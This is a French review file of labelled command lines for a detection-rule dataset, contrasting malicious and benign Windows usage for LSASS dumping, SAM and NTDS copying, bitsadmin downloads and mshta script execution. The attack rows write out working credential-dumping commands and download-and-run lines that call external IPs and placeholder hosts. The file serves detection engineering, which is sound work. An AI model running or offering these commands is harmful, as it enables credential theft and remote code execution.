# Relecture des étiquettes : lot test2

Si une étiquette est fausse, corrigez le fichier dans `data/scenarios/` puis relancez `python -m sigmaforge.dataset`.

## T1003.001 : Copie de la mémoire de LSASS par comsvcs

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | synthetic | `rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump 588 C:\Windows\Temp\debug.out full` | `C:\Windows\System32\cmd.exe` | `CORP\adm_lopez` | Copie de LSASS avec un espace entre la DLL et la fonction, sortie en .out. |
| ATTAQUE | synthetic | `"C:\Windows\System32\rundll32.exe" C:\Windows\System32\comsvcs.dll, #24 884 \Windows\Temp\cache.dat full` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `NT AUTHORITY\SYSTEM` | Fonction appelée par son numéro, chemin de l'outil entre guillemets. |
| ATTAQUE | synthetic | `rundll32 "C:\Windows\System32\comsvcs.dll",MiniDump 1032 "C:\Users\Public\mem.zip" full` | `C:\Windows\System32\wbem\WmiPrvSE.exe` | `NT AUTHORITY\SYSTEM` | DLL et fichier de sortie entre guillemets, lancé par WMI. |
| ATTAQUE | synthetic | `rundll32 comsvcs,MiniDump 612 C:\Windows\Temp\sv.dmp full` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | DLL donnée sans extension, chemin court. |
| ATTAQUE | synthetic | `rundll32.exe c:\windows\system32\comsvcs.dll,#+0000024 756 c:\users\public\documents\lsa.log full` | `C:\Windows\System32\cmd.exe` | `NT AUTHORITY\SYSTEM` | Numéro de fonction écrit avec des zéros devant, chemin en minuscules. |
| ATTAQUE | synthetic | `rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump 648 D:\share\out.bin full` | `C:\Windows\Temp\svchelper.exe` | `CORP\svc_sql` | Lancé depuis un exécutable déposé dans Temp, sortie sur un autre disque. |
| ATTAQUE | synthetic | `RUNDLL32.EXE C:\WINDOWS\SYSTEM32\COMSVCS.DLL, MiniDump 704 C:\PerfLogs\p.tmp FULL` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `CORP\adm_ben` | Option de fin en majuscules et sortie dans PerfLogs. |
| ATTAQUE | synthetic | `rundll32.exe comsvcs.dll,#24 920 C:\ProgramData\Microsoft\Crypto\x.log full` | `C:\Windows\System32\svchost.exe` | `NT AUTHORITY\SYSTEM` | Appel par numéro, sans espace après la virgule, lancé par une tâche planifiée. |
| normal | sigmahq | `"C:\WINDOWS\system32\rundll32.exe" keymgr,KRShowKeyMgr` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `SigmaCatchVm\frack113` | Ouverture normale du gestionnaire de mots de passe Windows. |
| normal | synthetic | `rundll32.exe shell32.dll,Control_RunDLL inetcpl.cpl,,4` | `C:\Windows\explorer.exe` | `CORP\a.martin` | Ouverture des options Internet par le Panneau de configuration. |
| normal | synthetic | `rundll32.exe printui.dll,PrintUIEntry /in /n"\\printsrv01\HP-Etage2"` | `C:\Windows\System32\cmd.exe` | `CORP\helpdesk01` | Installation d'une imprimante réseau par le support. |
| normal | synthetic | `rundll32.exe user32.dll,LockWorkStation` | `C:\Windows\explorer.exe` | `CORP\s.benali` | Verrouillage de la session par l'utilisateur. |
| normal | synthetic | `rundll32.exe advapi32.dll,ProcessIdleTasks` | `C:\Windows\System32\svchost.exe` | `NT AUTHORITY\SYSTEM` | Tâche d'optimisation de Windows lancée par le système. |
| normal | synthetic | `rundll32.exe C:\Windows\System32\zipfldr.dll,RouteTheCall C:\Users\a.martin\Desktop\rapport.zip` | `C:\Windows\explorer.exe` | `CORP\a.martin` | Ouverture d'un dossier compressé depuis l'Explorateur. |
| normal | synthetic | `rundll32.exe C:\Windows\System32\url.dll,FileProtocolHandler https://intranet.corp.local/rh/conges` | `C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE` | `CORP\k.lemoine` | Ouverture d'un lien de l'intranet depuis le courrier. |
| normal | synthetic | `rundll32.exe sysdm.cpl,EditEnvironmentVariables` | `C:\Windows\explorer.exe` | `CORP\adm_ben` | Ouverture des variables d'environnement par un administrateur. |

## T1003.002 : Copie de la base SAM par reg.exe

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | sigmahq | `"reg" save HKLM\security\policy\secrets C:\Users\frack113\AppData\Local\Temp\secrets /y` | `C:\Windows\PSEXESVC.exe` | `AUTORITE NT\Système` | Vraie attaque : copie de la ruche SECURITY avec reg save, lancée par PsExec. |
| ATTAQUE | synthetic | `reg.exe save "HKLM\SAM" "C:\Windows\Temp\s.hiv" /y` | `C:\Windows\System32\cmd.exe` | `CORP\adm_lopez` | Copie de SAM avec le nom de la ruche et la sortie entre guillemets. |
| ATTAQUE | synthetic | `reg save HKLM\SYSTEM "C:\Users\Public\Libraries\sys.hive"` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `NT AUTHORITY\SYSTEM` | Copie de la ruche SYSTEM dans un dossier public. |
| ATTAQUE | synthetic | `"C:\Windows\system32\reg.exe" SAVE HKEY_LOCAL_MACHINE\SAM \\10.20.4.15\share$\sam.save` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Copie de SAM directement vers un partage réseau, nom long de la ruche. |
| ATTAQUE | synthetic | `reg.exe export HKLM\SECURITY C:\ProgramData\sec.reg /y` | `C:\Windows\PSEXESVC.exe` | `NT AUTHORITY\SYSTEM` | Export de la ruche SECURITY au format .reg, lancé par PsExec. |
| ATTAQUE | synthetic | `reg save hklm\sam sam.bak /y` | `C:\Windows\System32\cmd.exe` | `CORP\adm_ben` | Sortie sans chemin, le fichier est créé dans le dossier courant. |
| ATTAQUE | synthetic | `reg save hklm\system c:\temp\system.save /y` | `C:\Windows\System32\wsmprovhost.exe` | `CORP\adm_ben` | Copie de SYSTEM lancée à distance par WinRM, en minuscules. |
| ATTAQUE | synthetic | `C:\Windows\SysWOW64\reg.exe SAVE HKLM\SAM C:\Windows\Temp\sam.hiv` | `C:\Windows\Temp\svchelper.exe` | `CORP\svc_sql` | Version 32 bits de reg.exe lancée par un programme déposé dans Temp. |
| normal | sigmahq | `reg  query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v CurrentBuildNumber` | `C:\Windows\System32\cmd.exe` | `ATTACKRANGE\Administrator` | Lecture normale de la version de Windows dans le registre. |
| normal | sigmahq | `reg  query HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Nls\Language` | `C:\Windows\System32\cmd.exe` | `DESKTOP-54JCEU5\marco` | Lecture normale de la langue du système dans le registre. |
| normal | synthetic | `reg export HKLM\SOFTWARE\Policies\Contoso C:\Backup\contoso_policy.reg /y` | `C:\Windows\System32\cmd.exe` | `CORP\adm_lopez` | Sauvegarde d'une clé de stratégie de l'entreprise avant modification. |
| normal | synthetic | `reg save HKCU\Software\SimonTatham C:\Users\a.martin\Documents\putty.hiv /y` | `C:\Windows\System32\cmd.exe` | `CORP\a.martin` | Sauvegarde des réglages de PuTTY de l'utilisateur, ruche utilisateur. |
| normal | synthetic | `reg export "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" C:\Temp\winlogon_backup.reg /y` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Export de la clé Winlogon pour garder une copie des réglages. |
| normal | synthetic | `reg add HKLM\SOFTWARE\Contoso\Agent /v SiteCode /t REG_SZ /d PAR01 /f` | `C:\Windows\CCM\CcmExec.exe` | `NT AUTHORITY\SYSTEM` | Écriture d'une valeur de l'agent d'inventaire par l'outil de déploiement. |
| normal | synthetic | `reg save HKLM\SOFTWARE\Contoso\Inventory D:\Sauvegardes\inv.hiv /y` | `C:\Windows\System32\cmd.exe` | `CORP\svc_backup` | Sauvegarde planifiée de la clé d'un logiciel métier vers le disque de sauvegarde. |
| normal | synthetic | `reg query HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters /v Hostname` | `C:\Windows\System32\cmd.exe` | `CORP\helpdesk01` | Lecture du nom de machine dans la clé Tcpip, simple diagnostic réseau. |

## T1003.003 : Copie de la base NTDS par ntdsutil

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | synthetic | `ntdsutil.exe "activate instance ntds" ifm "create full C:\Windows\Temp\n" quit quit` | `C:\Windows\System32\cmd.exe` | `CORP\adm_ben` | IFM complet avec noms longs des commandes, sortie dans Temp. |
| ATTAQUE | synthetic | `ntdsutil "ac i ntds" "ifm" "create sysvol full c:\perflogs\ifm" q q` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `CORP\adm_lopez` | IFM avec le dossier SYSVOL, sortie dans PerfLogs. |
| ATTAQUE | synthetic | `ntdsutil.exe "ac i ntds" ifm "create full \\10.1.2.3\dump$\ifm" q q` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | IFM écrit directement sur un partage réseau. |
| ATTAQUE | synthetic | `NTDSUTIL.EXE "AC I NTDS" "IFM" "CREATE FULL C:\USERS\PUBLIC\X" "Q" "Q"` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `CORP\adm_ben` | Tout en majuscules, chaque argument entre guillemets. |
| ATTAQUE | synthetic | `C:\Windows\System32\ntdsutil.exe "activate instance ntds" "ifm" "create full C:\ProgramData\ifm_dc01" "q" "q"` | `C:\Windows\System32\wbem\WmiPrvSE.exe` | `NT AUTHORITY\SYSTEM` | Lancé par WMI en SYSTEM, chemin complet de l'outil. |
| ATTAQUE | synthetic | `ntdsutil "ac i ntds" "ifm" "create rodc C:\Temp\r" q q` | `C:\Windows\System32\cmd.exe` | `CORP\adm_lopez` | Variante IFM pour contrôleur en lecture seule (create rodc). |
| ATTAQUE | synthetic | `"C:\Windows\system32\ntdsutil.exe" "ac i ntds" "ifm" "create full C:\Users\svc_bkp\AppData\Local\Temp\i" q q` | `C:\Windows\System32\wsmprovhost.exe` | `CORP\svc_bkp` | Lancé à distance par WinRM, chemin de l'outil entre guillemets. |
| ATTAQUE | synthetic | `ntdsutil "ac i ntds" "ifm" "create full C:\Windows\debug\ifm" "q" "q"` | `C:\Windows\System32\svchost.exe` | `NT AUTHORITY\SYSTEM` | Lancé par une tâche planifiée, sortie dans un dossier système peu surveillé. |
| normal | synthetic | `ntdsutil "metadata cleanup" "connections" "connect to server DC01" q "select operation target" "list domains" q q` | `C:\Windows\System32\cmd.exe` | `CORP\adm_lopez` | Nettoyage des métadonnées après le retrait d'un ancien contrôleur. |
| normal | synthetic | `ntdsutil "ac i ntds" "files" "info" q q` | `C:\Windows\System32\cmd.exe` | `CORP\adm_ben` | Affichage de la taille et de l'emplacement des fichiers de la base. |
| normal | synthetic | `ntdsutil "ac i ntds" "semantic database analysis" "go" q q` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `CORP\adm_dupont` | Analyse de cohérence de la base sans copie. |
| normal | synthetic | `ntdsutil "ac i ntds" "files" "integrity" q q` | `C:\Windows\System32\cmd.exe` | `CORP\adm_lopez` | Vérification de l'intégrité de la base avant une maintenance. |
| normal | synthetic | `ntdsutil "ac i ntds" "ifm" "create full D:\Sauvegardes\IFM_DC01" q q` | `C:\Windows\System32\cmd.exe` | `CORP\svc_backup` | Média IFM préparé par le compte de sauvegarde pour installer un nouveau contrôleur. |
| normal | synthetic | `ntdsutil "roles" "connections" "connect to server DC02.corp.local" q "transfer PDC" q q` | `C:\Windows\System32\cmd.exe` | `CORP\adm_ben` | Transfert du rôle PDC vers un autre contrôleur lors d'une maintenance. |
| normal | synthetic | `ntdsutil "partition management" "connections" "connect to server DC01" q "list" q q` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Liste des partitions du domaine. |
| normal | synthetic | `ntdsutil "snapshot" "activate instance ntds" "list all" q q` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `CORP\adm_lopez` | Liste des instantanés existants de la base. |

## T1197 : Téléchargement par bitsadmin

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | sigmahq | `bitsadmin  /transfer n https://raw.githubusercontent.com/redcanaryco/atomic-red-team/refs/heads/master/atomics/T1047/bin/calc.dll C:\Users\Public\Music\calc.dll` | `?` | `swachchhanda\xodih` | Vraie attaque : téléchargement d'une DLL depuis un site de partage de code vers Public. |
| ATTAQUE | sigmahq | `bitsadmin  /transfer n https://github.com/redcanaryco/atomic-red-team/raw/master/atomics/T1047/bin/calc.dll C:\Users\Public\calc.dll` | `?` | `swachchhanda\xodih` | Vraie attaque : téléchargement d'une DLL vers le dossier Public. |
| ATTAQUE | synthetic | `bitsadmin.exe /transfer job1 /download /priority high http://185.220.101.45/payload.exe C:\Users\a.martin\AppData\Local\Temp\p.exe` | `C:\Windows\System32\cmd.exe` | `CORP\a.martin` | Téléchargement d'un exécutable depuis une adresse IP vers le dossier Temp de l'utilisateur. |
| ATTAQUE | synthetic | `BITSADMIN /TRANSFER "Updater" https://cdn-update-check.example.net/svc.dll C:\Users\jdoe\AppData\Local\Temp\svc.dll` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `CORP\j.doe` | Outil et option en majuscules, nom de tâche entre guillemets. |
| ATTAQUE | synthetic | `bitsadmin.exe /addfile dl http://45.9.148.12/a.exe C:\Users\Public\Downloads\a.exe` | `C:\Windows\System32\cmd.exe` | `CORP\k.lemoine` | Téléchargement en plusieurs étapes, ici l'ajout du fichier à la tâche BITS. |
| ATTAQUE | synthetic | `"C:\Windows\System32\bitsadmin.exe" /transfer m /download https://paste.example.org/raw/9fK2 C:\Users\Public\Documents\m.ps1` | `C:\Windows\System32\cmd.exe` | `CORP\s.benali` | Script PowerShell téléchargé depuis un site de texte vers Public, chemin de l'outil entre guillemets. |
| ATTAQUE | synthetic | `bitsadmin /transfer q /download http://files.badhost.top:8080/s.exe C:\Users\jdoe\Downloads\s.exe` | `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE` | `CORP\j.doe` | Port non standard, lancé depuis une macro Word. |
| ATTAQUE | synthetic | `bitsadmin /transfer job /download https://203.0.113.77/stage2.bin C:\Users\Public\Libraries\s2.bin` | `C:\Windows\System32\wscript.exe` | `CORP\a.martin` | Charge utile binaire depuis une IP vers Public, lancé par un script. |
| normal | synthetic | `bitsadmin /list /allusers /verbose` | `C:\Windows\System32\cmd.exe` | `CORP\adm_lopez` | Liste des tâches BITS en cours, simple supervision. |
| normal | synthetic | `bitsadmin /transfer WUpatch /download /priority low https://download.microsoft.com/download/a/b/KB5034441.msu C:\Windows\Temp\KB5034441.msu` | `C:\Windows\CCM\CcmExec.exe` | `NT AUTHORITY\SYSTEM` | Correctif téléchargé chez Microsoft par l'outil de déploiement, en SYSTEM. |
| normal | synthetic | `bitsadmin /transfer inv /download \\deploy01\apps\agent\setup.msi C:\Windows\Temp\agent.msi` | `C:\Windows\System32\cmd.exe` | `CORP\svc_deploy` | Copie d'un installateur depuis le serveur de déploiement interne. |
| normal | synthetic | `bitsadmin /getstate ReportJob1` | `C:\Windows\System32\cmd.exe` | `CORP\adm_ben` | Lecture de l'état d'une tâche BITS de rapport. |
| normal | synthetic | `bitsadmin /cancel ReportJob1` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `CORP\adm_dupont` | Annulation d'une tâche bloquée. |
| normal | synthetic | `bitsadmin /info "AppUpdateJob" /verbose` | `C:\Windows\System32\cmd.exe` | `CORP\helpdesk01` | Affichage des détails d'une tâche de mise à jour. |
| normal | synthetic | `bitsadmin /transfer AgentCfg /download https://updates.contoso.local/agent/config.xml "C:\Program Files\Contoso Agent\config.xml"` | `C:\Program Files\Contoso Agent\updater.exe` | `NT AUTHORITY\SYSTEM` | Mise à jour de la configuration d'un agent par son propre programme, depuis le serveur interne. |
| normal | synthetic | `bitsadmin /resume WUpatch` | `C:\Windows\System32\cmd.exe` | `CORP\adm_lopez` | Reprise d'une tâche de mise à jour mise en pause. |

## T1218.005 : Exécution de script par mshta

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | synthetic | `mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""cmd /c whoami > C:\Users\Public\w.txt"",0:close")` | `C:\Windows\System32\cmd.exe` | `CORP\a.martin` | VBScript dans la commande qui lance une commande cachée et écrit dans Public. |
| ATTAQUE | synthetic | `mshta.exe https://cdn.fileshare-docs.net/invoice.hta` | `C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE` | `CORP\s.benali` | Fichier HTA téléchargé depuis un site externe, ouvert depuis un courriel. |
| ATTAQUE | synthetic | `mshta.exe C:\Users\a.martin\Downloads\update.hta` | `C:\Windows\explorer.exe` | `CORP\a.martin` | Fichier HTA dans le dossier Téléchargements de l'utilisateur. |
| ATTAQUE | synthetic | `"C:\Windows\System32\mshta.exe" http://198.51.100.23/a` | `C:\Windows\System32\cmd.exe` | `CORP\k.lemoine` | Adresse HTTP vers une IP, sans extension .hta, chemin de l'outil entre guillemets. |
| ATTAQUE | synthetic | `MSHTA.EXE javascript:var s=new ActiveXObject("WScript.Shell");s.Run("powershell -w hidden -ep bypass -f C:\\Users\\Public\\r.ps1",0);close();` | `C:\Windows\System32\wscript.exe` | `CORP\j.doe` | JavaScript dans la commande qui lance un script PowerShell caché, outil en majuscules. |
| ATTAQUE | synthetic | `mshta.exe "javascript:a=new ActiveXObject('Shell.Application');a.ShellExecute('cmd.exe','/c ipconfig /all > C:\\Users\\Public\\i.txt','','open',0);close()"` | `C:\Windows\System32\cmd.exe` | `CORP\a.martin` | JavaScript entre guillemets qui lance une commande par Shell.Application. |
| ATTAQUE | synthetic | `mshta C:\Users\jdoe\AppData\Local\Temp\inv.hta` | `C:\Windows\System32\wscript.exe` | `CORP\j.doe` | Fichier HTA dans le dossier Temp de l'utilisateur, lancé par un script. |
| ATTAQUE | synthetic | `mshta vbscript:Close(Execute("GetObject(""script:https://pastebin.example.com/raw/Xk3p"")"))` | `C:\Windows\System32\cmd.exe` | `CORP\s.benali` | VBScript qui charge un script distant par GetObject. |
| normal | synthetic | `mshta.exe "C:\Program Files\Contoso Helpdesk\launcher.hta"` | `C:\Windows\explorer.exe` | `CORP\a.martin` | Lanceur HTA du support, installé dans Program Files. |
| normal | synthetic | `mshta.exe \\corp.local\NETLOGON\welcome.hta` | `C:\Windows\System32\cmd.exe` | `CORP\k.lemoine` | Page d'accueil HTA du script de connexion, sur le partage NETLOGON du domaine. |
| normal | synthetic | `"C:\Windows\System32\mshta.exe" "C:\Program Files (x86)\Canon\Setup\install.hta"` | `C:\Program Files (x86)\Canon\Setup\setup.exe` | `CORP\adm_ben` | Assistant d'installation d'un pilote d'imprimante, lancé par son installateur. |
| normal | synthetic | `mshta.exe vbscript:Close(MsgBox("Redemarrage planifie ce soir a 22h",64,"Service IT"))` | `C:\Windows\System32\cmd.exe` | `CORP\adm_lopez` | Message de maintenance affiché aux utilisateurs par le service informatique. |
| normal | synthetic | `mshta.exe "C:\ProgramData\Contoso\Inventory\inv_form.hta"` | `C:\Windows\CCM\CcmExec.exe` | `NT AUTHORITY\SYSTEM` | Formulaire d'inventaire déployé par l'outil de gestion de parc. |
| normal | synthetic | `mshta.exe "http://intranet.corp.local/apps/timesheet.hta"` | `C:\Windows\explorer.exe` | `CORP\s.benali` | Application interne de saisie des heures, hébergée sur l'intranet. |
| normal | synthetic | `mshta.exe "C:\Program Files\Common Files\Vendor\eula.hta" /accept` | `C:\Windows\System32\msiexec.exe` | `NT AUTHORITY\SYSTEM` | Fenêtre de licence d'un logiciel, lancée par Windows Installer. |
| normal | synthetic | `mshta.exe "C:\Program Files (x86)\HP\Support\diag_wizard.hta"` | `C:\Windows\explorer.exe` | `CORP\k.lemoine` | Assistant de diagnostic du constructeur, installé avec le pilote. |

## Bruit de fond commun aux 5 scénarios

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| normal | otrf | `C:\windows\system32\TSTheme.exe -Embedding` | `C:\Windows\System32\svchost.exe` | `THESHIRE\pgustavo` | Session Bureau à distance. |
| normal | otrf | `"C:\Windows\System32\WUDFHost.exe" -HostGUID:{193a1820-d9ac-4997-8c55-be817523f6aa} -IoEventPortName:\UMDFCommunicationPorts\WUDF\HostProcess-d80a8884-7d43-4e5e-8ad2-571c4a1fc1f6 -SystemEventPortName:\UMDFCommunicationPorts\WUDF\HostProcess-3cfaf20f-7bef-4936-b223-536b844bcc8f -IoCancelEventPortName:\UMDFCommunicationPorts\WUDF\HostProcess-f188fd9b-b9cd-4220-8757-81abacc121ab -NonStateChangingEventPortName:\UMDFCommunicationPorts\WUDF\HostProcess-c939f772-72eb-4f35-926a-0afd0f101ca9 -LifetimeId:f24ba4cb-c5d9-441f-a349-07efda5ad05e -DeviceGroupId: -HostArg:0` | `C:\Windows\System32\services.exe` | `NT AUTHORITY\LOCAL SERVICE` | Pilote en mode utilisateur. |
| normal | otrf | `"LogonUI.exe" /flags:0x0 /state0:0xa3c06855 /state1:0x41c64e6d` | `C:\Windows\System32\winlogon.exe` | `NT AUTHORITY\SYSTEM` | Écran de connexion. |
| normal | otrf | `rdpclip` | `C:\Windows\System32\svchost.exe` | `THESHIRE\pgustavo` | Presse-papiers du Bureau à distance. |
| normal | otrf | `taskhostw.exe KEYROAMING` | `C:\Windows\System32\svchost.exe` | `THESHIRE\pgustavo` | Tâche planifiée Windows. |
| normal | otrf | `C:\windows\system32\svchost.exe -k netsvcs -p -s DsmSvc` | `C:\Windows\System32\services.exe` | `NT AUTHORITY\SYSTEM` | Service Windows. |
| normal | otrf | `"C:\windows\system32\backgroundTaskHost.exe" -ServerName:CortanaUI.AppXy7vb4pc2dr3kc93kfc509b1d0arkfb2x.mca` | `C:\Windows\System32\svchost.exe` | `THESHIRE\pgustavo` | Tâche de fond Windows. |
| normal | otrf | `C:\windows\system32\svchost.exe -k LocalSystemNetworkRestricted -s ScDeviceEnum` | `C:\Windows\System32\services.exe` | `NT AUTHORITY\SYSTEM` | Service Windows. |
| normal | otrf | `C:\windows\system32\dxgiadaptercache.exe` | `C:\Windows\System32\svchost.exe` | `NT AUTHORITY\SYSTEM` | Cache graphique Windows. |
| normal | otrf | `gpupdate.exe /target:user` | `C:\Windows\System32\svchost.exe` | `NT AUTHORITY\NETWORK SERVICE` | Mise à jour des stratégies. |
